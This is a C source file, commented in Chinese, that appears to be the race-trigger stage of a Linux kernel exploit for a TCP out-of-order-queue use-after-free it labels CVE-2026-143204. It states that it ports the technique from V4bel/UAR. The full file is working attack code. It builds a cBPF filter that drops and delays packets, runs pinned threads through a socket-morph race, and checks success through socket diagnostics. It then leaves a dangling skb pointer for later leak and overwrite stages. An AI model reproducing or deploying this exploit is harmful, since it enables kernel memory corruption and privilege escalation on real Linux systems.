/* uaf_143204.c — CVE-2026-143204 ofo 灌入 + 竞态触发（V4bel/UAR 移植）
 *
 * 机制（4.19.191 与 v7.0 路径同构，已逐行核对）：
 *   1. victim：AF_INET6 双栈 listener + TCP_DEFER_ACCEPT + 热 cBPF。
 *      滤波器：app 首字节 'L' → RET 0（丢弃，制造 seq 空洞）；
 *              'P' → 4082 条热指令后放行（延迟 rx 处理，撑竞态窗口）；
 *              其它('V') → 放行。
 *   2. 三线程 pin 三核：old（connect 进 listener，发 'P'）、
 *      v（victim 自身 connect 出去）、q（connect victim，发 L(96)+V(64)）。
 *   3. morph：connect(victim, AF_UNSPEC) 拆掉 LISTEN 态 →
 *      v/q 随即 TCP 同时打开（simultaneous open）→ q 的 L 被 BPF 丢弃
 *      → rcv_nxt 停在 L 前 → V(seq 领先 96) 落 ofo。
 *   4. 'P' 热路径处理完 → tcp_check_req → inet_csk_reqsk_queue_add 发现
 *      父非 TCP_LISTEN → inet_child_forget → tcp_disconnect(child) →
 *      skb_rbtree_purge 释放 child 侧（浅拷贝自父）的 ofo 树 = V 被
 *      kfree_skb，父 tcp_sock.out_of_order_queue/ooo_last_skb 悬挂。
 *   5. gate：tcpi_rcv_ooopack != 0 && rmem == 0 && backlog == 0
 *      （IPV6_MINHOPCOUNT shield 挡 RST，保住悬挂态）。
 *
 * 4.19 锚点：tcp_sock.out_of_order_queue=0x760、ooo_last_skb=0x768。
 */
#include "uar.h"
#include <poll.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <limits.h>
#include <sys/time.h>
#include <linux/filter.h>
#include <linux/sock_diag.h>
#include <netinet/tcp.h>

#ifndef SO_MEMINFO
#define SO_MEMINFO 55
#endif

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif
#ifndef TCP_DEFER_ACCEPT
#define TCP_DEFER_ACCEPT 9
#endif
#ifndef TCP_USER_TIMEOUT
#define TCP_USER_TIMEOUT 18
#endif
#ifndef IPV6_MINHOPCOUNT
#define IPV6_MINHOPCOUNT 74
#endif
#ifndef SO_SNDBUF
#define SO_SNDBUF 7
#endif

#define CBPF_HOT_INSNS          4082U
#define LOST_LEN                96U
#define OOO_LEN                 64U
#define CONNECT_TIMEOUT_MS      500U
#define BARRIER_TIMEOUT_MS      2000U
#define RACE_DELAY_US           1000U
#define RACE_BASE_PORT          41920U
#define RACE_PORT_GAP           256U
#define RACE_MAX_ATTEMPTS       8U
/* 热滤波放大：旧线程发 1KB 线性载荷（首字节 'P'，其余填 nlattr 链
 * [len=4,type=1]），每条 SKF_AD_NLATTR 辅助调用会线性扫完整条链。 */
#define RACE_PAYLOAD_LEN        1024U
#define RACE_NLATTR_A           80U   /* skb->data( TCP 头) + 80 落入载荷 */

/* ---- 竞态配置（真机调优点） ---- */
struct uar_race_config {
    unsigned delay_us;      /* morph 前 busy-wait */
    unsigned lead_ns;       /* morph 到 lanes go 的间隔 */
    unsigned v_lag_ns;      /* v 车道滞后 */
    unsigned q_lag_ns;      /* q 车道滞后 */
    unsigned attempts;
};

static struct uar_race_config g_race_cfg = {
    .delay_us = RACE_DELAY_US,
    .lead_ns  = 2000,
    .v_lag_ns = 0,
    .q_lag_ns = 0,
    .attempts = RACE_MAX_ATTEMPTS,
};

/* ---- 结果（供 leak/land 使用） ---- */
int      g_victim_fd = -1;
int      g_q_fd = -1;
int      g_old_fd = -1;
unsigned g_victim_ooo = 0;
int g_race_old_cpu = 1;
int g_race_q_cpu = 3;

static uint64_t now_ns(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static uint64_t deadline_ms(unsigned ms)
{
    return now_ns() + (uint64_t)ms * 1000000ULL;
}

static void busy_wait_us(unsigned us)
{
    uint64_t end = now_ns() + (uint64_t)us * 1000ULL;
    while (now_ns() < end)
        ;
}

static int set_int_opt(int fd, int level, int opt, int val)
{
    return setsockopt(fd, level, opt, &val, sizeof(val)) == 0 ? 0 : errno;
}

static int send_once(int fd, const void *buf, size_t len)
{
    for (;;) {
        ssize_t n = send(fd, buf, len, MSG_DONTWAIT | MSG_NOSIGNAL);
        if (n == (ssize_t)len)
            return 0;
        if (n < 0 && (errno == EINTR || errno == EAGAIN || errno == EINPROGRESS)) {
            struct pollfd p = { .fd = fd, .events = POLLOUT };
            if (poll(&p, 1, CONNECT_TIMEOUT_MS) <= 0)
                return errno ? errno : ETIMEDOUT;
            continue;
        }
        return n < 0 ? errno : EIO;
    }
}

static int connect_until(int fd, const struct sockaddr *sa, socklen_t sl,
                         uint64_t deadline)
{
    unsigned fast = 0;
    for (;;) {
        int r = connect(fd, sa, sl);
        if (r == 0 || (r < 0 && errno == EISCONN))
            return 0;
        if (r < 0 && errno != EINPROGRESS && errno != EALREADY && errno != EINTR)
            return errno;
        if (now_ns() >= deadline)
            return ETIMEDOUT;
        if (fast >= 64)
            break;
        fast++;
    }
    for (;;) {
        struct pollfd p = { .fd = fd, .events = POLLOUT };
        int r, serr = 0;
        socklen_t el = sizeof(serr);
        if (now_ns() >= deadline)
            return ETIMEDOUT;
        r = poll(&p, 1, CONNECT_TIMEOUT_MS);
        if (r < 0) {
            if (errno == EINTR)
                continue;
            return errno;
        }
        if (r == 0)
            return ETIMEDOUT;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &serr, &el) != 0)
            return errno;
        return serr;
    }
}

/* ---- 热 cBPF：'P' 走大量热指令，'L' 丢弃，其余放行 ----
 * 4.19 __sk_filter_charge 按迁移成 eBPF 后的 prog->len 计费：
 *   filter_size = 56 + 8*len < optmem_max(20480) → eBPF 预算 ~2488 条。
 * 普通 PAY_OFFSET 每条只占 4 条 eBPF（3 MOV + CALL），620 次在 TCG 下
 * 仅 ~200us，盖不住 q 车道 connect+2×send 的 ~1.2ms。
 * 改用配对热指令：
 *   LD IMM 80            (1 条 eBPF，把辅助调用参数 a 复位到载荷区)
 *   LD W ABS NLATTR      (3 MOV + CALL = 4 条 eBPF)
 * 旧线程的 'P' 载荷填满 4 字节 nlattr(type=1)，每次 NLATTR 扫描整条链
 * (~244 个 attr)，480+ 次调用把 P 处理拉到毫秒级，且不增加 eBPF 预算。
 */
unsigned g_filter_len = BPF_MAXINSNS;
static unsigned g_hot_pairs;

static unsigned calc_ebpf_budget(void)
{
    long om = 20480;
    FILE *f = fopen("/proc/sys/net/core/optmem_max", "r");
    long budget;
    if (f) {
        if (fscanf(f, "%ld", &om) != 1)
            om = 20480;
        fclose(f);
    }
    /* filter_size = 56 + 8*len_ebpf < optmem_max。
     * 固定开销 ~55 条（2 次 LD ABS/IND 迁移各 8~13 条 + prologue 7 等）。 */
    budget = (om - 1 - 56) / 8 - 64;
    if (budget < 64)
        budget = 64;
    if (budget > 20000)
        budget = 20000;
    return (unsigned)budget;
}

struct sock_filter *uar_build_hot_filter(void)
{
    struct sock_filter *prog;
    size_t i = 0, jump_over_hot, classifier;
    unsigned pairs, total, budget, k;

    budget = calc_ebpf_budget();
    /* 每条 pair = LD IMM(1) + NLATTR(4) = 5 条 eBPF；固定 56。 */
    pairs = (budget > 56) ? (budget - 56) / 5 : 0;
    /* classic 上限 4096：total = 18 + 2*pairs */
    if (pairs > (BPF_MAXINSNS - 18U) / 2U)
        pairs = (BPF_MAXINSNS - 18U) / 2U;
    if (pairs < 1)
        pairs = 1;
    total = 18U + 2U * pairs;
    g_filter_len = total;
    g_hot_pairs = pairs;
    UAR_LOG("热滤波器: classic=%u (nlat_pairs=%u, payload=%u) eBPF预算=%u",
            total, pairs, RACE_PAYLOAD_LEN, budget);

    prog = calloc(total, sizeof(*prog));
    if (!prog)
        return NULL;
#define INSN(code, jt, jf, k) \
    (struct sock_filter){ (unsigned short)(code), (jt), (jf), (k) }
    prog[i++] = INSN(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
    prog[i++] = INSN(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
    prog[i++] = INSN(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
    prog[i++] = INSN(BPF_MISC | BPF_TAX, 0, 0, 0);
    prog[i++] = INSN(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
    prog[i++] = INSN(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
    prog[i++] = INSN(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
    prog[i++] = INSN(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    prog[i++] = INSN(BPF_JMP | BPF_JEQ | BPF_K, 1, 0, (uint32_t)'P');
    jump_over_hot = i++;
    for (k = 0; k < pairs; k++) {
        prog[i++] = INSN(BPF_LD | BPF_IMM, 0, 0, RACE_NLATTR_A);
        prog[i++] = INSN(BPF_LD | BPF_W | BPF_ABS, 0, 0,
                         (uint32_t)(SKF_AD_OFF + SKF_AD_NLATTR));
    }
    prog[i++] = INSN(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
    prog[i++] = INSN(BPF_LDX | BPF_IMM, 0, 0, 1);
    prog[i++] = INSN(BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
    prog[i++] = INSN(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 16);
    prog[i++] = INSN(BPF_RET | BPF_A, 0, 0, 0);
    classifier = i;
    prog[jump_over_hot] = INSN(BPF_JMP | BPF_JA, 0, 0,
                               (uint32_t)(classifier - jump_over_hot - 1U));
    prog[i++] = INSN(BPF_JMP | BPF_JEQ | BPF_K, 0, 1, (uint32_t)'L');
    prog[i++] = INSN(BPF_RET | BPF_K, 0, 0, 0);
    prog[i++] = INSN(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
#undef INSN
    if (i != total) {
        free(prog);
        return NULL;
    }
    return prog;
}

static int attach_hot_filter(int fd, const struct sock_filter *prog)
{
    struct sock_fprog bpf = {
        .len = (unsigned short)g_filter_len,
        .filter = (struct sock_filter *)prog,
    };
    return setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &bpf, sizeof(bpf)) == 0
               ? 0 : errno;
}

static int make_victim(const struct sock_filter *filter, uint16_t port,
                       struct sockaddr_in6 *out)
{
    struct sockaddr_in6 a;
    socklen_t al = sizeof(*out);
    int fd, one = 1, zero = 0, tmo = 3000;

    fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (set_int_opt(fd, SOL_SOCKET, SO_REUSEADDR, one) ||
        set_int_opt(fd, IPPROTO_IPV6, IPV6_V6ONLY, zero) ||
        set_int_opt(fd, IPPROTO_TCP, TCP_NODELAY, one) ||
        set_int_opt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, one) ||
        set_int_opt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, tmo)) {
        int e = errno;
        close(fd);
        return -e;
    }
    memset(&a, 0, sizeof(a));
    a.sin6_family = AF_INET6;
    a.sin6_port = htons(port);
    a.sin6_addr = in6addr_any;
    if (bind(fd, (struct sockaddr *)&a, sizeof(a)) != 0 || listen(fd, 16) != 0) {
        int e = errno;
        close(fd);
        return -e;
    }
    int err = attach_hot_filter(fd, filter);
    if (err) {
        close(fd);
        return -err;
    }
    if (getsockname(fd, (struct sockaddr *)out, &al) != 0) {
        int e = errno;
        close(fd);
        return -e;
    }
    out->sin6_addr = in6addr_loopback;
    return fd;
}

static int make_q(uint16_t port, struct sockaddr_in6 *out)
{
    socklen_t al = sizeof(*out);
    int fd, one = 1, tmo = 3000;

    fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (set_int_opt(fd, SOL_SOCKET, SO_REUSEADDR, one) ||
        set_int_opt(fd, IPPROTO_TCP, TCP_NODELAY, one) ||
        set_int_opt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, tmo)) {
        int e = errno;
        close(fd);
        return -e;
    }
    memset(out, 0, sizeof(*out));
    out->sin6_family = AF_INET6;
    out->sin6_port = htons(port);
    out->sin6_addr = in6addr_loopback;
    if (bind(fd, (struct sockaddr *)out, sizeof(*out)) != 0 ||
        getsockname(fd, (struct sockaddr *)out, &al) != 0) {
        int e = errno;
        close(fd);
        return -e;
    }
    return fd;
}

/* ---- 线程参数 ---- */
struct old_arg {
    atomic_int ready, go, cancel, armed, done, error;
    uint16_t port;
    int cpu;
    int fd;
    uint64_t t_armed, t_send0, t_send1;
};

struct lane_arg {
    atomic_int ready, go, cancel, done;
    int fd, cpu;
    bool sender;
    struct sockaddr_in6 dest;
    struct old_arg *old;
    uint64_t start_ns, deadline_ns;
    atomic_int l_done, v_done, l_before_v, peer_inflight_at_v;
    int final_error;
    uint64_t v_sent_ns;
    /* 细粒度时序诊断 */
    uint64_t t_conn_enter, t_conn_ret, t_early_l_end, t_early_v_end;
    uint64_t t_connected, t_first_errno;
    ssize_t early_l, early_v;
};

static void old_init(struct old_arg *a, uint16_t port, int cpu)
{
    memset(a, 0, sizeof(*a));
    a->port = port;
    a->cpu = cpu;
    a->fd = -1;
}

static void *old_thread(void *op)
{
    struct old_arg *a = op;
    struct sockaddr_in6 addr;
    unsigned char pbuf[RACE_PAYLOAD_LEN];
    unsigned k;

    /* 'P' 载荷：首字节 'P'，其余为 4 字节 nlattr 链 [len=4, type=1]，
     * 供热滤波器里的 SKF_AD_NLATTR 扫描放大。 */
    for (k = 0; k < sizeof(pbuf); k++)
        pbuf[k] = (unsigned char)((k & 3U) == 0 ? 4 :
                                  ((k & 3U) == 2 ? 1 : 0));
    pbuf[0] = 'P';

    uar_pin_cpu(a->cpu);
    memset(&addr, 0, sizeof(addr));
    addr.sin6_family = AF_INET6;
    addr.sin6_addr = in6addr_loopback;
    addr.sin6_port = htons(a->port);
    a->fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (a->fd < 0) {
        atomic_store(&a->error, errno);
        atomic_store(&a->ready, 1);
        atomic_store(&a->armed, 1);
        atomic_store(&a->done, 1);
        return NULL;
    }
    set_int_opt(a->fd, IPPROTO_TCP, TCP_NODELAY, 1);
    if (connect_until(a->fd, (struct sockaddr *)&addr, sizeof(addr),
                      deadline_ms(CONNECT_TIMEOUT_MS))) {
        atomic_store(&a->error, EIO);
        atomic_store(&a->ready, 1);
        atomic_store(&a->armed, 1);
        atomic_store(&a->done, 1);
        return NULL;
    }
    atomic_store(&a->ready, 1);
    while (atomic_load(&a->go) == 0) {
        if (atomic_load(&a->cancel)) {
            atomic_store(&a->error, ECANCELED);
            atomic_store(&a->armed, 1);
            atomic_store(&a->done, 1);
            return NULL;
        }
    }
    atomic_store(&a->armed, 1);
    a->t_armed = now_ns();
    a->t_send0 = now_ns();
    if (send_once(a->fd, pbuf, sizeof(pbuf)) != 0)
        atomic_store(&a->error, EIO);
    a->t_send1 = now_ns();
    atomic_store(&a->done, 1);
    return NULL;
}

static void lane_init(struct lane_arg *l, int fd, int cpu, bool sender,
                      const struct sockaddr_in6 *dest, struct old_arg *old)
{
    memset(l, 0, sizeof(*l));
    l->fd = fd;
    l->cpu = cpu;
    l->sender = sender;
    l->dest = *dest;
    l->old = old;
}

static void *dual_thread(void *op)
{
    struct lane_arg *l = op;
    unsigned char lost[LOST_LEN], vic[OOO_LEN];

    uar_pin_cpu(l->cpu);
    memset(lost, 'L', sizeof(lost));
    memset(vic, 'V', sizeof(vic));
    atomic_store(&l->ready, 1);
    while (atomic_load(&l->go) == 0) {
        if (atomic_load(&l->cancel)) {
            l->final_error = ECANCELED;
            goto out;
        }
    }
    while (now_ns() < l->start_ns)
        ;
    l->t_conn_enter = now_ns();
    int r = connect(l->fd, (struct sockaddr *)&l->dest, sizeof(l->dest));
    int e = r == 0 ? 0 : errno;
    l->t_conn_ret = now_ns();
    l->t_first_errno = (uint64_t)(unsigned)e;
    if (r != 0 && e != EINPROGRESS && e != EALREADY && e != EINTR && e != EISCONN) {
        l->final_error = e;
        goto out;
    }
    if (l->sender) {
        ssize_t n1 = send(l->fd, lost, sizeof(lost), MSG_DONTWAIT | MSG_NOSIGNAL);
        l->t_early_l_end = now_ns();
        l->early_l = n1;
        if (n1 == (ssize_t)sizeof(lost))
            atomic_store(&l->l_done, 1);
        ssize_t n2 = send(l->fd, vic, sizeof(vic), MSG_DONTWAIT | MSG_NOSIGNAL);
        l->t_early_v_end = now_ns();
        l->early_v = n2;
        if (n2 == (ssize_t)sizeof(vic)) {
            l->v_sent_ns = now_ns();
            atomic_store(&l->v_done, 1);
            atomic_store(&l->l_before_v, atomic_load(&l->l_done));
            atomic_store(&l->peer_inflight_at_v,
                         atomic_load(&l->old->done) == 0 ? 1 : 0);
        }
    }
    l->final_error = connect_until(l->fd, (struct sockaddr *)&l->dest,
                                   sizeof(l->dest), l->deadline_ns);
    l->t_connected = now_ns();
    if (l->sender && l->final_error == 0 && !atomic_load(&l->l_done)) {
        if (send(l->fd, lost, sizeof(lost), MSG_DONTWAIT | MSG_NOSIGNAL) ==
            (ssize_t)sizeof(lost))
            atomic_store(&l->l_done, 1);
    }
    if (l->sender && l->final_error == 0 && atomic_load(&l->l_done) &&
        !atomic_load(&l->v_done)) {
        if (send(l->fd, vic, sizeof(vic), MSG_DONTWAIT | MSG_NOSIGNAL) ==
            (ssize_t)sizeof(vic)) {
            l->v_sent_ns = now_ns();
            atomic_store(&l->v_done, 1);
            atomic_store(&l->l_before_v, atomic_load(&l->l_done));
            atomic_store(&l->peer_inflight_at_v,
                         atomic_load(&l->old->done) == 0 ? 1 : 0);
        }
    }
out:
    atomic_store(&l->done, 1);
    return NULL;
}

/* 4.19 uapi tcp_info 无 tcpi_rcv_ooopack（5.x 才有），gate 用替代证据：
 * FIONREAD==0（receive_queue 空，V 在 ofo 不占它）+ q 侧 unacked<=1
 * （L 被 BPF 丢不 ACK 常驻 1，V 进 ofo 会被 ACK）。 */
static int read_unacked(int fd, unsigned *out)
{
    struct tcp_info ti;
    socklen_t l = sizeof(ti);
    if (getsockopt(fd, IPPROTO_TCP, TCP_INFO, &ti, &l) != 0)
        return errno;
    *out = ti.tcpi_unacked;
    return 0;
}

static int read_fionread(int fd, unsigned *bytes)
{
    int v = 0;
    if (ioctl(fd, FIONREAD, &v) != 0)
        return errno;
    *bytes = (unsigned)v;
    return 0;
}

static int read_meminfo(int fd, unsigned *rmem, unsigned *backlog)
{
    /* 4.19 已有 SO_MEMINFO(55)：与上游同源的 sk_rmem_alloc / sk_backlog。 */
    uint32_t mi[SK_MEMINFO_VARS];
    socklen_t l = sizeof(mi);

    memset(mi, 0, sizeof(mi));
    if (getsockopt(fd, SOL_SOCKET, SO_MEMINFO, mi, &l) != 0)
        return errno;
    if (l < (SK_MEMINFO_BACKLOG + 1U) * sizeof(mi[0]))
        return EPROTO;
    *rmem = mi[SK_MEMINFO_RMEM_ALLOC];
    *backlog = mi[SK_MEMINFO_BACKLOG];
    return 0;
}

static bool wait_atomic(atomic_int *w, uint64_t deadline)
{
    while (atomic_load(w) == 0) {
        if (now_ns() >= deadline)
            return false;
    }
    return true;
}

static int run_one_race(const struct sock_filter *filter,
                        unsigned attempt, int cpu_old, int cpu_morph,
                        int cpu_v, int cpu_q)
{
    struct sockaddr_in6 vaddr, qaddr;
    struct sockaddr unspec = { .sa_family = AF_UNSPEC };
    struct old_arg old;
    struct lane_arg vlane, qlane;
    pthread_t t_old, t_v, t_q;
    uint64_t start_ns, dl;
    unsigned ooo = 0, ooo_after = 0, rmem = UINT_MAX, backlog = UINT_MAX;
    int victim_fd = -1, q_fd = -1, err = 0;
    bool morphed = false, has_old = false, has_v = false, has_q = false;
    uint64_t tm_go, tm_armed, tm_bw, tm_morph, tm_lanes, tm_lanes_done;
    uint16_t vport = (uint16_t)(RACE_BASE_PORT + attempt);
    uint16_t qport = (uint16_t)(RACE_BASE_PORT + RACE_PORT_GAP + attempt);

    uar_pin_cpu(cpu_morph);
    victim_fd = make_victim(filter, vport, &vaddr);
    if (victim_fd < 0)
        return victim_fd;
    q_fd = make_q(qport, &qaddr);
    if (q_fd < 0) {
        close(victim_fd);
        return q_fd;
    }
    old_init(&old, ntohs(vaddr.sin6_port), cpu_old);
    lane_init(&vlane, victim_fd, cpu_v, false, &qaddr, &old);
    lane_init(&qlane, q_fd, cpu_q, true, &vaddr, &old);

    if (pthread_create(&t_v, NULL, dual_thread, &vlane))
        goto fail;
    has_v = true;
    if (pthread_create(&t_q, NULL, dual_thread, &qlane))
        goto fail;
    has_q = true;
    if (!wait_atomic(&vlane.ready, deadline_ms(BARRIER_TIMEOUT_MS)) ||
        !wait_atomic(&qlane.ready, deadline_ms(BARRIER_TIMEOUT_MS))) {
        err = ETIMEDOUT;
        goto fail;
    }
    if (pthread_create(&t_old, NULL, old_thread, &old))
        goto fail;
    has_old = true;
    if (!wait_atomic(&old.ready, deadline_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load(&old.error)) {
        err = atomic_load(&old.error);
        if (!err)
            err = ETIMEDOUT;
        goto fail;
    }
    atomic_store(&old.go, 1);
    tm_go = now_ns();
    if (!wait_atomic(&old.armed, deadline_ms(BARRIER_TIMEOUT_MS))) {
        err = ETIMEDOUT;
        goto fail;
    }
    tm_armed = now_ns();
    busy_wait_us(g_race_cfg.delay_us);
    tm_bw = now_ns();
    if (connect(victim_fd, &unspec, sizeof(unspec)) != 0) {
        err = errno;
        goto fail;
    }
    tm_morph = now_ns();
    morphed = true;
    (void)morphed;

    start_ns = now_ns() + g_race_cfg.lead_ns;
    dl = deadline_ms(CONNECT_TIMEOUT_MS);
    vlane.start_ns = start_ns + g_race_cfg.v_lag_ns;
    qlane.start_ns = start_ns + g_race_cfg.q_lag_ns;
    vlane.deadline_ns = dl;
    qlane.deadline_ns = dl;
    atomic_store(&vlane.go, 1);
    atomic_store(&qlane.go, 1);
    tm_lanes = now_ns();

    /* V 发出后立刻采样 candidate gate：此时 old 的 P 热滤波仍在跑，
     * victim 侧 V 还在 ofo（rmem_alloc>0 且 FIONREAD==0）。若等 lanes
     * 线程 join 完再读，old 可能刚好结束并 purge。 */
    wait_atomic(&qlane.v_done, dl);
    read_unacked(q_fd, &ooo);
    unsigned v_fion = UINT_MAX, v_rmem = 0, v_bl = 0;
    int e_fion = read_fionread(victim_fd, &v_fion);
    int e_mem = read_meminfo(victim_fd, &v_rmem, &v_bl);
    bool inflight_at_sample = atomic_load(&old.done) == 0;

    wait_atomic(&vlane.done, dl);
    wait_atomic(&qlane.done, dl);
    pthread_join(t_v, NULL);
    has_v = false;
    pthread_join(t_q, NULL);
    has_q = false;
    tm_lanes_done = now_ns();

    if (attempt <= 3) {
        if (atomic_load(&old.done)) {
            UAR_LOG("timing#%u: go->armed=%lld armed->bw=%lld bw->morph=%lld "
                    "morph->lanes=%lld lanes->done=%lld | old: armed@+%lld "
                    "send=%lld send_end@+%lld | q.v_sent@+%lld",
                    attempt,
                    (long long)(tm_armed - tm_go),
                    (long long)(tm_bw - tm_armed),
                    (long long)(tm_morph - tm_bw),
                    (long long)(tm_lanes - tm_morph),
                    (long long)(tm_lanes_done - tm_lanes),
                    (long long)(old.t_armed - tm_go),
                    (long long)(old.t_send1 - old.t_send0),
                    (long long)(old.t_send1 - tm_go),
                    (long long)(qlane.v_sent_ns - tm_go));
        } else {
            UAR_LOG("timing#%u: go->armed=%lld armed->bw=%lld bw->morph=%lld "
                    "morph->lanes=%lld lanes->done=%lld | old: START@+%lld "
                    "RUNNING(done=0) | q.v_sent@+%lld (old 窗口内)",
                    attempt,
                    (long long)(tm_armed - tm_go),
                    (long long)(tm_bw - tm_armed),
                    (long long)(tm_morph - tm_bw),
                    (long long)(tm_lanes - tm_morph),
                    (long long)(tm_lanes_done - tm_lanes),
                    (long long)(old.t_armed - tm_go),
                    (long long)(qlane.v_sent_ns - tm_go));
        }
        UAR_LOG("  q.lane#%u: enter@+%lld ret@+%lld(err=%llu) "
                "early_l=%zd@+%lld early_v=%zd@+%lld conn_done@+%lld "
                "lanes_go->enter=%lld",
                attempt,
                (long long)(qlane.t_conn_enter - tm_go),
                (long long)(qlane.t_conn_ret - tm_go),
                (unsigned long long)qlane.t_first_errno,
                qlane.early_l, (long long)(qlane.t_early_l_end - tm_go),
                qlane.early_v, (long long)(qlane.t_early_v_end - tm_go),
                (long long)(qlane.t_connected - tm_go),
                (long long)(qlane.t_conn_enter - tm_lanes));
    }

    {
        /* 4.19 无 tcpi_rcv_ooopack：proxy = L/V 两段都未被累计 ACK
         * （unacked==2，L 被丢形成空洞）+ victim 侧 FIONREAD==0（V 不在
         * receive_queue）+ rmem_alloc>0（V 的 skb 已计入接收侧 ofo）。 */
        bool candidate = atomic_load(&qlane.v_done) &&
                         atomic_load(&qlane.peer_inflight_at_v) &&
                         atomic_load(&qlane.l_before_v) && inflight_at_sample &&
                         ooo == 2 && e_fion == 0 && v_fion == 0 &&
                         e_mem == 0 && v_rmem > 0;
        bool connected = vlane.final_error == 0 && qlane.final_error == 0;
        if (!(candidate && connected)) {
            UAR_LOG("miss1: v_done=%d inflight=%d l_before_v=%d unacked=%u "
                    "vfion=%u vrmem=%u vbl=%u connected=%d(v_err=%d q_err=%d) "
                    "l_done=%d old_done=%d",
                    atomic_load(&qlane.v_done),
                    atomic_load(&qlane.peer_inflight_at_v),
                    atomic_load(&qlane.l_before_v), ooo, v_fion, v_rmem, v_bl,
                    (int)connected, vlane.final_error, qlane.final_error,
                    atomic_load(&qlane.l_done), atomic_load(&old.done));
            goto fail;
        }
    }

    /* shield：MINHOPCOUNT=200 使回程 RST/HOP 超限被丢，保住悬挂态 */
    set_int_opt(victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);
    if (!wait_atomic(&old.done, deadline_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load(&old.error)) {
        err = atomic_load(&old.error);
        if (!err)
            err = ETIMEDOUT;
        goto fail;
    }
    pthread_join(t_old, NULL);
    has_old = false;

    read_unacked(q_fd, &ooo_after);
    read_meminfo(victim_fd, &rmem, &backlog);
    if (!(rmem == 0 && backlog == 0)) {
        UAR_LOG("miss2: rmem=%u backlog=%u unacked_after=%u", rmem, backlog, ooo_after);
        goto fail;
    }

    /* root gate 通过：hazardous root 就绪 */
    g_victim_fd = victim_fd;
    g_q_fd = q_fd;
    g_old_fd = old.fd;
    g_victim_ooo = ooo;
    UAR_LOG("race OK: attempt=%u ooo=%u (悬挂 ofo root 就绪)", attempt, ooo);
    return 0;

fail:
    if (has_v) {
        atomic_store(&vlane.cancel, 1);
        atomic_store(&vlane.go, 1);
        pthread_join(t_v, NULL);
    }
    if (has_q) {
        atomic_store(&qlane.cancel, 1);
        atomic_store(&qlane.go, 1);
        pthread_join(t_q, NULL);
    }
    if (has_old) {
        atomic_store(&old.cancel, 1);
        atomic_store(&old.go, 1);
        pthread_join(t_old, NULL);
    }
    if (q_fd >= 0)
        close(q_fd);
    if (victim_fd >= 0)
        close(victim_fd);
    if (old.fd >= 0)
        close(old.fd);
    return err ? -err : -EAGAIN;
}

static int fill_ofo_queue(void)
{
    struct sock_filter *filter = uar_build_hot_filter();
    int cpu_old, cpu_morph, cpu_v, cpu_q;

    if (!filter) {
        UAR_LOG("热滤波器构造失败");
        return -1;
    }
    /* 4 vCPU：old/morph/v/q 各占一核（真机 NR_CPUS=8，PREEMPT=y） */
    cpu_morph = 0;
    cpu_old = 1;
    g_race_old_cpu = cpu_old;
    cpu_v = 2;
    cpu_q = 3;
    g_race_q_cpu = cpu_q;
    UAR_LOG("ofo 竞态开始: attempts=%u delay=%uus",
            g_race_cfg.attempts, g_race_cfg.delay_us);

    for (unsigned i = 1; i <= g_race_cfg.attempts; i++) {
        int r = run_one_race(filter, i, cpu_old, cpu_morph, cpu_v, cpu_q);
        if (r == 0) {
            free(filter);
            return 0;
        }
        UAR_LOG("attempt %u 未过 gate (%d)，继续", i, r);
    }
    free(filter);
    return -1;
}

int uar_trigger_143204(void)
{
    UAR_LOG("143204 触发开始：ofo UAF（sk_buff @ skbuff_fclone_cache）");
    if (fill_ofo_queue() < 0) {
        UAR_LOG("ofo 灌入失败（gate 未过）");
        return -1;
    }
    UAR_LOG("143204 悬挂态就绪: victim=%d q=%d old=%d",
            g_victim_fd, g_q_fd, g_old_fd);
    return 0;
}
